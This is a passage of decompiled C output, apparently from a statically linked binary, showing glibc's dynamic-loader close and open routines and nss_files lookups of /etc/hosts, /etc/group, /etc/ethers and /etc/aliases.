            *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c7df9;
            local_58 = ppuVar9;
            FUN_004b1c90(0,&LAB_004de4a0,puVar10);
            bVar6 = puVar10[0x354];
            ppuVar9 = local_58;
            uVar14 = (uint)local_48;
          }
          puVar10[0x356] = puVar10[0x356] | 4;
          local_48 = (undefined **)CONCAT71(local_48._1_7_,1);
          local_50 = (undefined **)
                     CONCAT44(local_50._4_4_,((int)local_50 + 1) - (uint)((bVar6 & 0x20) == 0));
          if (uVar29 < uVar14) {
            uVar14 = uVar29;
          }
LAB_004c7c09:
          uVar24 = uVar24 + 1;
          if (local_40 == (undefined **)uVar24) goto LAB_004c7dae;
        }
        if ((bVar6 & 3) != 2) goto LAB_004c7c09;
        if (*(long *)(puVar10 + 0x2f8) == 0) {
          lVar25 = *(long *)(puVar10 + 0x400);
          if (lVar25 == 0) {
            ppuVar18 = *(undefined ***)(puVar10 + 0x3c8);
            uVar23 = 1;
            ppuVar16 = (undefined **)*ppuVar18;
            puVar28 = (undefined *)0x0;
            if (ppuVar16 == (undefined **)0x0) goto LAB_004c7d79;
LAB_004c7c6b:
            lVar25 = 8;
            bVar6 = 0;
            puVar12 = (undefined *)ppuVar16;
            do {
              while (puVar10 + 0x308 == puVar12) {
LAB_004c7cae:
                puVar12 = *(undefined **)((long)ppuVar18 + lVar25);
                uVar23 = uVar23 + 1;
                lVar25 = lVar25 + 8;
                if (puVar12 == (undefined *)0x0) goto LAB_004c7cbf;
              }
              if (ppuVar27 != *(undefined ***)(puVar12 + -0x2c8)) {
                *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c8634;
                FUN_004200d0("tmap->l_ns == nsid","dl-close.c",0x149,"_dl_close_worker");
              }
              if (*(int *)(puVar12 + 300) == -1) goto LAB_004c7cae;
              puVar12 = *(undefined **)((long)ppuVar18 + lVar25);
              bVar6 = 1;
              lVar25 = lVar25 + 8;
            } while (puVar12 != (undefined *)0x0);
LAB_004c7cbf:
            if (bVar6 != 0) {
              local_68 = (undefined **)(puVar10 + 0x3a0);
              if (ppuVar18 == local_68) {
LAB_004c7e60:
                local_60 = *(undefined ***)(puVar10 + 0x3c0);
                *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c7e9c;
                local_a8 = ppuVar9;
                local_a0 = ppuVar18;
                local_98 = puVar28;
                local_90 = uVar14;
                local_72 = bVar6;
                local_70 = ppuVar16;
                local_58 = (undefined **)FUN_0043c4b0((long)local_60 * 8);
                ppuVar16 = local_70;
                ppuVar18 = local_a0;
                ppuVar9 = local_a8;
                puVar28 = local_98;
                uVar14 = local_90;
                bVar6 = local_72;
                if (local_58 == (undefined **)0x0) {
                  *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c7ee8;
                  FUN_004b1c30(0xc,"dlclose",0,"cannot create scope list");
                }
              }
              else {
                local_58 = local_68;
                local_60 = (undefined **)0x4;
                if (3 < uVar23) goto LAB_004c7e60;
              }
              local_70 = ppuVar27;
              lVar25 = 0;
              ppuVar21 = ppuVar18 + 1;
              do {
                while (((undefined **)(puVar10 + 0x308) == ppuVar16 ||
                       (*(int *)((long)ppuVar16 + 300) == -1))) {
                  local_58[lVar25] = (undefined *)ppuVar16;
                  lVar25 = lVar25 + 1;
                  ppuVar16 = (undefined **)*ppuVar21;
                  ppuVar21 = ppuVar21 + 1;
                  if (ppuVar16 == (undefined **)0x0) goto LAB_004c7d49;
                }
                if (puVar28 != (undefined *)0x0) {
                  local_58[lVar25] = puVar28;
                  lVar25 = lVar25 + 1;
                  puVar28 = (undefined *)0x0;
                }
                ppuVar16 = (undefined **)*ppuVar21;
                ppuVar21 = ppuVar21 + 1;
              } while (ppuVar16 != (undefined **)0x0);
LAB_004c7d49:
              local_58[lVar25] = (undefined *)0x0;
              *(undefined ***)(puVar10 + 0x3c8) = local_58;
              if (ppuVar18 == local_68) {
                local_71 = bVar6;
              }
              else {
                local_58 = (undefined **)CONCAT44(local_58._4_4_,uVar14);
                *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c7f00;
                local_68 = ppuVar9;
                iVar8 = FUN_004b74f0();
                local_71 = local_71 & iVar8 == 0;
                ppuVar9 = local_68;
                uVar14 = (uint)local_58;
              }
              *(undefined ***)(puVar10 + 0x3c0) = local_60;
              goto LAB_004c7d79;
            }
            if (puVar28 == (undefined *)0x0) goto LAB_004c7d79;
          }
          else {
            if (*(long *)(lVar25 + 8) == 0) {
              lVar19 = 0x10;
              uVar17 = 1;
            }
            else {
              uVar23 = 1;
              do {
                iVar8 = (int)uVar23;
                uVar17 = iVar8 + 1;
                uVar23 = (ulong)uVar17;
              } while (*(long *)(lVar25 + uVar23 * 8) != 0);
              lVar19 = (ulong)(iVar8 + 2) << 3;
            }
            *(uint *)(puVar10 + 0x300) = uVar17;
            *(long *)(puVar10 + 0x2f8) = lVar19 + lVar25;
            ppuVar18 = *(undefined ***)(puVar10 + 0x3c8);
            ppuVar16 = (undefined **)*ppuVar18;
            if (ppuVar16 != (undefined **)0x0) {
              puVar28 = puVar10 + 0x2f8;
              uVar23 = 2;
              goto LAB_004c7c6b;
            }
          }
          *(undefined8 *)(puVar10 + 0x2f8) = 0;
          *(undefined4 *)(puVar10 + 0x300) = 0;
        }
        else {
          ppuVar18 = *(undefined ***)(puVar10 + 0x3c8);
          ppuVar16 = (undefined **)*ppuVar18;
          if (ppuVar16 != (undefined **)0x0) {
            puVar28 = (undefined *)0x0;
            uVar23 = 1;
            goto LAB_004c7c6b;
          }
        }
LAB_004c7d79:
        if ((*(long *)(puVar10 + 0x318) != 0) &&
           (*(int *)(*(long *)(puVar10 + 0x318) + 0x424) != -1)) {
          *(undefined8 *)(puVar10 + 0x318) = 0;
        }
        if (uVar29 < uVar14) {
          uVar14 = uVar29;
        }
        uVar24 = uVar24 + 1;
      } while (local_40 != (undefined **)uVar24);
LAB_004c7dae:
      uVar29 = local_8c;
      local_40 = ppuVar27;
      if ((char)local_48 != '\0') {
        local_58 = (undefined **)CONCAT44(local_58._4_4_,uVar14);
        *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c7f8e;
        local_60 = ppuVar9;
        local_70 = (undefined **)FUN_00465b40(ppuVar27);
        *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c7fa2;
        FUN_00465b80(local_70,2);
        cVar7 = DAT_005503e0;
        uVar26 = (uint)local_58;
        ppuVar27 = local_40;
        ppuVar9 = local_60;
        if ((int)local_50 == 0) {
          if ((DAT_005503e0 == '\0') &&
             ((local_71 != 0 || ((DAT_00563a38 != (long *)0x0 && (*DAT_00563a38 != 0)))))) {
LAB_004c7fde:
            local_58 = local_40;
            local_50 = local_60;
            local_40 = (undefined **)CONCAT44(local_40._4_4_,uVar26);
            *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c7fef;
            FUN_004b75b0();
            ppuVar9 = local_50;
            ppuVar27 = local_58;
            plVar2 = DAT_00563a38;
            uVar26 = SUB84(local_40,0);
            if (DAT_00563a38 != (long *)0x0) {
              lVar25 = *DAT_00563a38;
              while (lVar25 != 0) {
                *plVar2 = lVar25 + -1;
                lVar25 = plVar2[lVar25];
                *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c802b;
                FUN_0043c9f0(lVar25);
                lVar25 = *plVar2;
              }
            }
          }
        }
        else {
          plVar2 = (long *)(&PTR_PTR_00550510)[(long)local_40 * 0xe];
          for (uVar14 = *(uint *)(plVar2 + 1); uVar24 = (ulong)uVar14, uVar14 != 0;
              uVar14 = uVar14 - 1) {
            lVar25 = *plVar2;
            if ((*(byte *)(*(long *)(lVar25 + (ulong)(uVar14 - 1) * 8) + 0x356) & 4) == 0) {
              if (*(uint *)(plVar2 + 1) != (int)local_50 + uVar14) {
                uVar23 = 0;
                uVar14 = 0;
                do {
                  lVar19 = *(long *)(lVar25 + uVar23 * 8);
                  if ((*(byte *)(lVar19 + 0x356) & 4) == 0) {
                    if (uVar14 != (uint)uVar23) {
                      *(long *)(lVar25 + (ulong)uVar14 * 8) = lVar19;
                    }
                    uVar14 = uVar14 + 1;
                  }
                  uVar23 = uVar23 + 1;
                } while (uVar24 != uVar23);
              }
              break;
            }
          }
          *(uint *)(plVar2 + 1) = uVar14;
          if (cVar7 == '\0') goto LAB_004c7fde;
        }
        local_40 = (undefined **)CONCAT44(local_40._4_4_,uVar26);
        *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c8055;
        local_58 = ppuVar27;
        local_50 = ppuVar9;
        FUN_004362d0(&DAT_00550400);
        *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c8061;
        FUN_004362d0(&DAT_00550440);
        ppuVar27 = local_50;
        uVar14 = (uint)local_40;
        if ((uint)local_40 < uVar29) {
          uVar24 = (ulong)local_40 & 0xffffffff;
          local_40 = (undefined **)((ulong)local_40 & 0xffffffffffffff00);
          ppuVar18 = (undefined **)0x0;
          local_50 = (undefined **)0x0;
          ppuVar9 = ppuVar27 + uVar24;
          local_60 = (undefined **)((long)local_58 * 0x70 + 0x550528);
          ppuVar27 = ppuVar27 + ((uVar29 - 1) - uVar14) + uVar24 + 1;
          local_68 = &PTR_DAT_00550500 + (long)local_58 * 0xe;
          do {
            while (puVar10 = *ppuVar9, (puVar10[0x355] & 4) == 0) {
              bVar6 = puVar10[0x354];
              if ((bVar6 & 3) != 2) {
                *(undefined **)(puVar22 + lVar5 + -8) = &UNK_004c86c8;
                FUN_004200d0("imap->l_type == lt_loaded","dl-close.c",0x1f0,"_dl_close_worker");
              }
              if (*(long *)(puVar10 + 0x470) != 0) {
                if (DAT_0055deb8 != 0) {
                  uVar3 = *(undefined8 *)(puVar10 + 0x490);
                  *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c8393;
                  cVar7 = FUN_004c7780(uVar3,DAT_0055deb8,0,bVar6 >> 4 & 1);
                  if (cVar7 == '\0') {
                    DAT_0055dec8 = DAT_0055deb0;
                  }
                }
                ppuVar16 = *(undefined ***)(puVar10 + 0x488);
                local_40 = (undefined **)CONCAT71(local_40._1_7_,(char)local_48);
                if (1 < (long)ppuVar16 + 1U) {
                  local_40 = (undefined **)
                             CONCAT71(local_40._1_7_,
                                      local_50 == (undefined **)0x0 || local_50 == ppuVar16);
                  if (local_50 == (undefined **)0x0 || local_50 == ppuVar16) {
                    local_50 = (undefined **)((long)ppuVar16 - *(long *)(puVar10 + 0x470));
                    if (ppuVar18 == (undefined **)0x0) {
                      ppuVar18 = ppuVar16;
                    }
                  }
                  else {
                    ppuVar21 = (undefined **)((long)ppuVar16 - *(long *)(puVar10 + 0x470));
                    if (ppuVar21 == ppuVar18) {
                      local_40 = (undefined **)CONCAT71(local_40._1_7_,(char)local_48);
                      ppuVar18 = ppuVar16;
                    }
                    else if (DAT_0055dea0 == ppuVar18) {
                      DAT_0055dea0 = local_50;
                      local_40 = (undefined **)CONCAT71(local_40._1_7_,(char)local_48);
                      ppuVar18 = ppuVar16;
                      local_50 = ppuVar21;
                    }
                    else if (ppuVar16 == DAT_0055dea0) {
                      local_40 = (undefined **)CONCAT71(local_40._1_7_,(char)local_48);
                      DAT_0055dea0 = ppuVar21;
                    }
                    else {
                      if (ppuVar18 < ppuVar16) {
                        ppuVar18 = ppuVar16;
                        local_50 = ppuVar21;
                      }
                      local_40 = (undefined **)CONCAT71(local_40._1_7_,(char)local_48);
                    }
                  }
                }
              }
              if ((char)local_78 != '\0') {
                *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c8305;
                FUN_004362d0(local_60);
                puVar13 = (undefined4 *)local_68[10];
                if ((puVar13 != (undefined4 *)0x0) && (local_68[0xb] != (undefined *)0x0)) {
                  puVar20 = puVar13 + (long)local_68[0xb] * 8;
                  do {
                    if ((*(long *)(puVar13 + 2) != 0) && (puVar10 == *(undefined **)(puVar13 + 6)))
                    {
                      *(undefined8 *)(puVar13 + 2) = 0;
                      *puVar13 = 0;
                      local_68[0xc] = local_68[0xc] + -1;
                    }
                    puVar13 = puVar13 + 8;
                  } while (puVar20 != puVar13);
                }
                *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c831b;
                FUN_00436b20(local_60);
              }
              *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c8111;
              FUN_004cc270(puVar10);
              if (local_58 != (undefined **)0x0) {
                *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c85e4;
                FUN_004200d0("nsid == LM_ID_BASE","dl-close.c",0x27e,"_dl_close_worker");
              }
              lVar25 = *(long *)(puVar10 + 0x20);
              if (lVar25 == 0) {
                *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c866c;
                FUN_004200d0("imap->l_prev != NULL","dl-close.c",0x27f,"_dl_close_worker");
              }
              lVar19 = *(long *)(puVar10 + 0x18);
              _DAT_00550508 = _DAT_00550508 + -1;
              *(long *)(lVar25 + 0x18) = lVar19;
              if (lVar19 != 0) {
                *(long *)(lVar19 + 0x20) = lVar25;
              }
              *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c8149;
              FUN_004c9850(puVar10);
              uVar3 = *(undefined8 *)(puVar10 + 800);
              *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c8155;
              FUN_0043c9f0(uVar3);
              if (*(long *)(puVar10 + 0x388) != -1) {
                *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c8167;
                FUN_0043c9f0();
              }
              uVar3 = *(undefined8 *)(puVar10 + 0x408);
              *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c8173;
              FUN_0043c9f0(uVar3);
              if (((byte)DAT_00563d44 & 0x40) != 0) {
                uVar3 = *(undefined8 *)(puVar10 + 0x30);
                uVar4 = *(undefined8 *)(puVar10 + 8);
                *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c8403;
                FUN_0046bbf0("\nfile=%s [%lu];  destroying link map\n",uVar4,uVar3);
              }
              uVar3 = *(undefined8 *)(puVar10 + 8);
              *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c8189;
              FUN_0043c9f0(uVar3);
              lVar25 = *(long *)(puVar10 + 0x38);
              do {
                while (lVar19 = *(long *)(lVar25 + 8), *(int *)(lVar25 + 0x10) == 0) {
                  *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c81b8;
                  FUN_0043c9f0();
                  lVar25 = lVar19;
                  if (lVar19 == 0) goto LAB_004c81bd;
                }
                lVar25 = lVar19;
              } while (lVar19 != 0);
LAB_004c81bd:
              uVar3 = *(undefined8 *)(puVar10 + 0x400);
              *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c81c9;
              FUN_0043c9f0(uVar3);
              if (*(undefined **)(puVar10 + 0x3c8) != puVar10 + 0x3a0) {
                *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c81e1;
                FUN_0043c9f0();
              }
              if ((puVar10[0x355] & 0x10) != 0) {
                uVar3 = *(undefined8 *)(puVar10 + 0x2e0);
                *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c82f7;
                FUN_0043c9f0(uVar3);
              }
              if (*(long *)(puVar10 + 0x368) != -1) {
                *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c8201;
                FUN_0043c9f0();
              }
              if (*(long *)(puVar10 + 0x3f0) != -1) {
                *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c8213;
                FUN_0043c9f0();
              }
              if (puVar10 == DAT_00563ad0) {
                DAT_00563ad0 = (undefined *)0x0;
              }
              ppuVar9 = ppuVar9 + 1;
              *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c822c;
              FUN_0043c9f0(puVar10);
              if (ppuVar27 == ppuVar9) goto LAB_004c8235;
            }
            ppuVar9 = ppuVar9 + 1;
          } while (ppuVar27 != ppuVar9);
LAB_004c8235:
          local_48 = local_58;
          *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c8249;
          FUN_00436b20(&DAT_00550440);
          ppuVar27 = local_48;
          if ((char)local_40 != '\0') {
            lVar25 = DAT_0055de80 + 1;
            if (lVar25 == 0) {
              *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c868a;
              FUN_0046bf00(
                          "TLS generation counter wrapped!  Please report as described in <https://bugs.launchpad.net/ubuntu/+source/glibc/+bugs>.\n"
                          );
            }
            DAT_0055de80 = lVar25;
            if (DAT_0055dea0 == ppuVar18) {
              DAT_0055dea0 = local_50;
            }
          }
        }
        else {
          local_40 = local_58;
          *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c8644;
          FUN_00436b20(&DAT_00550440);
          ppuVar27 = local_40;
        }
        *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c828f;
        local_40 = ppuVar27;
        FUN_00436b20(&DAT_00550400);
        *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c829d;
        FUN_00465b80(local_70,0);
        if (((&PTR_DAT_00550500)[(long)local_40 * 0xe] == (undefined *)0x0) &&
           ((undefined **)((long)DAT_005504c8 + -1) == local_40)) {
          DAT_005504c8 = local_40;
        }
      }
    }
    if (DAT_00564268 != 2) {
      DAT_00564268 = 0;
      return;
    }
    param_1 = 0;
    ppuVar27 = local_40;
  } while( true );
}

// ---- FUN_004c9e60 @ 004c9e60 ----

long FUN_004c9e60(undefined8 param_1,uint param_2,undefined8 param_3,long param_4,undefined4 param_5
                 ,undefined8 param_6,undefined8 param_7)

{
  int iVar1;
  undefined4 uVar2;
  long lVar3;
  undefined8 local_e8;
  uint local_e0;
  undefined *local_d8;
  long local_d0;
  long local_c8;
  undefined4 local_c0;
  char local_bc;
  undefined4 local_b8;
  undefined8 local_b0;
  undefined8 local_a8;
  undefined1 local_98 [8];
  long local_90;
  undefined *local_80;
  
  if ((param_2 & 3) == 0) {
    FUN_004b1c30(0x16,param_1,0,"invalid mode for dlopen()");
  }
  FUN_004362d0(&DAT_00550480);
  if (param_4 != -1) {
    if ((param_4 + 2U & 0xfffffffffffffffd) != 0) {
      FUN_004b1c30(0x16,param_1,0,"invalid target namespace in dlmopen()");
    }
    local_a8 = param_7;
    local_e8 = param_1;
    local_e0 = param_2;
    local_c8 = param_4;
    local_b8 = param_5;
    local_b0 = param_6;
    if (((param_4 == -2) || (lVar3 = thunk_FUN_0043ea70(param_1,0x24), lVar3 != 0)) ||
       (lVar3 = thunk_FUN_0043ea70(param_1,0x2f), lVar3 == 0)) {
      iVar1 = FUN_004c8c50(param_3,local_98);
      if (iVar1 != 0) {
        local_80 = PTR_DAT_00550500;
      }
      lVar3 = local_c8;
      local_d8 = local_80;
      if (local_c8 == -2) {
        lVar3 = *(long *)(local_80 + 0x30);
        local_c8 = lVar3;
      }
    }
    else {
      local_d8 = (undefined *)0x0;
      lVar3 = 0;
    }
    local_d0 = FUN_004699f0(lVar3,param_1);
    if ((((local_d0 == 0) || (*(long *)(local_d0 + 0x2f8) == 0)) ||
        (((param_2 & 0x100) != 0 && ((*(byte *)(local_d0 + 0x354) & 0x20) == 0)))) ||
       (((param_2 & 0x1000) != 0 && (*(char *)(local_d0 + 0x357) == '\0')))) {
      uVar2 = FUN_004b1c90(local_98,FUN_004c9b20,&local_e8);
      FUN_0046e7d0();
      if (-1 < local_c8) {
        *(undefined4 *)(&DAT_0055051c + local_c8 * 0x70) = local_c0;
      }
      if (local_90 != 0) {
        if (local_bc == '\0') {
          *(undefined8 *)(&DAT_00550520 + local_c8 * 0x70) = 0;
        }
        if (local_d0 != 0) {
          FUN_004c86d0(local_d0,1);
        }
        FUN_00436b20(&DAT_00550480);
        FUN_004b1be0(uVar2,local_98,0);
      }
      lVar3 = FUN_00465b40();
      if (*(int *)(lVar3 + 0x18) != 0) {
        FUN_004200d0("r_state == RT_CONSISTENT","dl-open.c",0x3b4,"_dl_open");
      }
      FUN_00436b20(&DAT_00550480);
    }
    else {
      *(int *)(local_d0 + 0x350) = *(int *)(local_d0 + 0x350) + 1;
      FUN_00436b20(&DAT_00550480);
    }
    return local_d0;
  }
  FUN_00436b20(&DAT_00550480);
  FUN_004b1c30(0x16,param_1,0,"no more namespaces available for dlmopen()");
}

// ---- FUN_004cc270 @ 004cc270 ----

void FUN_004cc270(long param_1)

{
  FUN_0045af60(*(long *)(param_1 + 0x390),*(long *)(param_1 + 0x398) - *(long *)(param_1 + 0x390));
  return;
}

// ---- FUN_004cc290 @ 004cc290 ----

undefined8 FUN_004cc290(long *param_1,long param_2)

{
  ushort uVar1;
  int *piVar2;
  
  uVar1 = *(ushort *)(param_1 + 0x5e);
  if (uVar1 != 0) {
    piVar2 = (int *)(param_1[0x5c] + -0x38 + (ulong)uVar1 * 0x38);
    do {
      if ((*piVar2 == 1) &&
         ((ulong)((param_2 - *param_1) - *(long *)(piVar2 + 4)) < *(ulong *)(piVar2 + 10))) {
        return 1;
      }
      piVar2 = piVar2 + -0xe;
    } while (piVar2 != (int *)(param_1[0x5c] + -0x70 + (ulong)uVar1 * 0x38 +
                              (ulong)(uVar1 - 1) * -0x38));
  }
  return 0;
}

// ---- FUN_004d8c20 @ 004d8c20 ----

void FUN_004d8c20(void)

{
  FUN_004eac10(0,"/etc/aliases");
  return;
}

// ---- FUN_004d8c50 @ 004d8c50 ----

ulong FUN_004d8c50(long param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  uint uVar1;
  ulong uVar2;
  long in_FS_OFFSET;
  undefined8 *local_38;
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  uVar2 = FUN_004eaa90(&local_38,0,"/etc/aliases",param_4,0);
  if ((int)uVar2 == 1) {
    *(undefined4 *)(param_1 + 0x18) = 1;
    do {
      uVar1 = FUN_004d8600(*local_38,0,param_1,param_2,param_3,param_4);
    } while (uVar1 == 2);
    FUN_004eabf0(local_38);
    uVar2 = (ulong)uVar1;
  }
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar2;
  }
  FUN_0045c240();
}

// ---- FUN_004d8f80 @ 004d8f80 ----

void FUN_004d8f80(void)

{
  FUN_004eac10(1,"/etc/ethers");
  return;
}

// ---- FUN_004d8fb0 @ 004d8fb0 ----

int FUN_004d8fb0(undefined8 param_1,undefined8 param_2,ulong param_3,int *param_4)

{
  undefined4 uVar1;
  undefined8 uVar2;
  int iVar3;
  int iVar4;
  undefined4 uVar5;
  long in_FS_OFFSET;
  undefined8 *local_50;
  undefined8 local_48;
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  iVar3 = FUN_004eaa90(&local_50,1,"/etc/ethers",param_4,0);
  if (iVar3 == 1) {
    if (param_3 < 2) {
      *param_4 = 0x22;
      iVar3 = -2;
    }
    else {
      uVar2 = *local_50;
      uVar1 = *(undefined4 *)(in_FS_OFFSET + -0x18);
      do {
        iVar4 = FUN_004eaea0(uVar2,param_2,param_3,&local_48);
        if (iVar4 == 2) {
          iVar3 = 0;
          *(undefined4 *)(in_FS_OFFSET + -0x18) = uVar1;
          goto LAB_004d90ae;
        }
        if (iVar4 != 0) break;
        uVar5 = FUN_004d8dc0(param_2,param_1,param_2,param_3,param_4);
        iVar4 = FUN_004eae40(uVar2,local_48,uVar5);
        if (iVar4 == 0) {
          *(undefined4 *)(in_FS_OFFSET + -0x18) = uVar1;
          goto LAB_004d90ae;
        }
      } while (iVar4 == 0x16);
      *param_4 = iVar4;
      iVar3 = (iVar4 != 0x22) - 2;
    }
LAB_004d90ae:
    FUN_004eabf0(local_50);
  }
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return iVar3;
}

// ---- FUN_004d9410 @ 004d9410 ----

int FUN_004d9410(undefined8 param_1,undefined8 param_2,ulong param_3,int *param_4)

{
  undefined4 uVar1;
  undefined8 uVar2;
  int iVar3;
  int iVar4;
  undefined4 uVar5;
  long in_FS_OFFSET;
  undefined8 *local_50;
  undefined8 local_48;
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  iVar3 = FUN_004eaa90(&local_50,2,"/etc/group",param_4,0);
  if (iVar3 == 1) {
    if (param_3 < 2) {
      *param_4 = 0x22;
      iVar3 = -2;
    }
    else {
      uVar2 = *local_50;
      uVar1 = *(undefined4 *)(in_FS_OFFSET + -0x18);
      do {
        iVar4 = FUN_004eaea0(uVar2,param_2,param_3,&local_48);
        if (iVar4 == 2) {
          iVar3 = 0;
          *(undefined4 *)(in_FS_OFFSET + -0x18) = uVar1;
          goto LAB_004d950e;
        }
        if (iVar4 != 0) break;
        uVar5 = FUN_004eb080(param_2,param_1,param_2,param_3,param_4);
        iVar4 = FUN_004eae40(uVar2,local_48,uVar5);
        if (iVar4 == 0) {
          *(undefined4 *)(in_FS_OFFSET + -0x18) = uVar1;
          goto LAB_004d950e;
        }
      } while (iVar4 == 0x16);
      *param_4 = iVar4;
      iVar3 = (iVar4 != 0x22) - 2;
    }
LAB_004d950e:
    FUN_004eabf0(local_50);
  }
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return iVar3;
}

// ---- FUN_004da890 @ 004da890 ----

void FUN_004da890(void)

{
  FUN_004eac10(3,"/etc/hosts");
  return;
}

// ---- FUN_004da8c0 @ 004da8c0 ----

ulong FUN_004da8c0(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4,
                  undefined8 param_5)

{
  uint uVar1;
  ulong uVar2;
  long in_FS_OFFSET;
  undefined8 *local_38;
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  uVar2 = FUN_004eaa90(&local_38,3,"/etc/hosts");
  if ((int)uVar2 == 1) {
    uVar1 = FUN_004d9c30(*local_38,param_1,param_2,param_3,param_4,param_5,2);
    FUN_004eabf0(local_38);
    uVar2 = (ulong)uVar1;
  }
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar2;
  }
  FUN_0045c240();
}

// ---- FUN_004dab70 @ 004dab70 ----

int FUN_004dab70(undefined8 param_1,uint param_2,undefined8 *param_3,long param_4,ulong param_5,
                undefined8 param_6,undefined8 param_7,undefined8 param_8,undefined8 *param_9)

{
  long *plVar1;
  long lVar2;
  int iVar3;
  long lVar4;
  long lVar5;
  ulong uVar6;
  undefined8 extraout_RDX;
  ulong uVar7;
  long *plVar8;
  long in_FS_OFFSET;
  bool bVar9;
  undefined8 uVar10;
  
  uVar7 = (ulong)(-(int)param_4 & 7);
  lVar4 = 0;
  if (uVar7 < param_5) {
    lVar4 = param_5 - uVar7;
  }
  uVar10 = 0x4dabbf;
  lVar5 = FUN_004eadd0("/etc/hosts");
  if (lVar5 == 0) {
    iVar3 = -1;
    if (*(int *)(in_FS_OFFSET + -0x18) == 0xb) {
      iVar3 = -2;
    }
  }
  else {
    while( true ) {
      uVar6 = (ulong)param_2;
      iVar3 = FUN_004d9c30(lVar5,param_3,param_4 + uVar7,lVar4,param_6,param_7);
      if (iVar3 != 1) break;
      uVar10 = 0x4dac14;
      iVar3 = thunk_FUN_0043e9e0(param_1,*param_3);
      if (iVar3 == 0) {
LAB_004dac49:
        bVar9 = true;
        iVar3 = 1;
        if ((DAT_00563fa0 & 0x10) != 0) {
          iVar3 = FUN_004d9d60(lVar5,param_1,param_2,param_3,param_4 + uVar7,lVar4,param_6,param_7);
          bVar9 = iVar3 == 1;
        }
        FUN_0042b970(lVar5);
        if (param_9 == (undefined8 *)0x0) {
          return iVar3;
        }
        if (!bVar9) {
          return iVar3;
        }
        *param_9 = *param_3;
        return iVar3;
      }
      plVar8 = (long *)param_3[1];
      lVar2 = *plVar8;
      while (lVar2 != 0) {
        uVar10 = 0x4dac45;
        iVar3 = thunk_FUN_0043e9e0(param_1);
        if (iVar3 == 0) goto LAB_004dac49;
        plVar1 = plVar8 + 1;
        plVar8 = plVar8 + 1;
        lVar2 = *plVar1;
      }
    }
    FUN_0042b970(lVar5,uVar10,extraout_RDX,uVar6);
  }
  return iVar3;
}

// ---- FUN_004dad40 @ 004dad40 ----

int FUN_004dad40(undefined8 param_1,long *param_2,long *param_3,ulong param_4,int *param_5,
                undefined4 *param_6)

{
  bool bVar1;
  int iVar2;
  int iVar3;
  long lVar4;
  ulong uVar5;
  undefined8 *puVar6;
  undefined8 uVar7;
  long lVar8;
  long *plVar9;
  long *plVar10;
  long in_FS_OFFSET;
  bool bVar11;
  long *local_70;
  undefined8 local_68;
  long *local_60;
  undefined4 local_58;
  int local_54;
  undefined8 *local_50;
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  lVar4 = FUN_004eadd0("/etc/hosts");
  bVar1 = false;
  local_70 = param_2;
  if (lVar4 != 0) {
    do {
      while( true ) {
        local_60 = (long *)0x0;
        uVar5 = (ulong)(-(int)param_3 & 7);
        param_3 = (long *)((long)param_3 + uVar5);
        bVar11 = param_4 < uVar5;
        param_4 = param_4 - uVar5;
        if (bVar11) {
          param_4 = 0;
        }
        iVar2 = FUN_004d9c30(lVar4,&local_68,param_3,param_4,param_5,param_6);
        plVar10 = local_60;
        uVar7 = local_68;
        if (iVar2 != 1) {
          if ((iVar2 != 0) || (!bVar1)) goto LAB_004db00f;
          if ((DAT_00563fa0 & 0x10) == 0) {
            FUN_004200d0("(_res_hconf.flags & HCONF_FLAG_MULTI) != 0","nss_files/files-hosts.c",
                         0x1e2,"_nss_files_gethostbyname4_r");
          }
          goto LAB_004db00a;
        }
        iVar2 = thunk_FUN_0043e9e0(param_1,local_68,0);
        if (iVar2 == 0) break;
        if (*plVar10 != 0) {
          iVar2 = 0;
          plVar9 = plVar10;
          do {
            plVar9 = plVar9 + 1;
            iVar3 = thunk_FUN_0043e9e0(param_1);
            if (iVar3 == 0) {
              iVar2 = iVar2 + 1;
              lVar8 = (long)iVar2;
              plVar9 = plVar10 + lVar8;
              goto LAB_004dae83;
            }
            iVar2 = iVar2 + 1;
          } while (*plVar9 != 0);
        }
      }
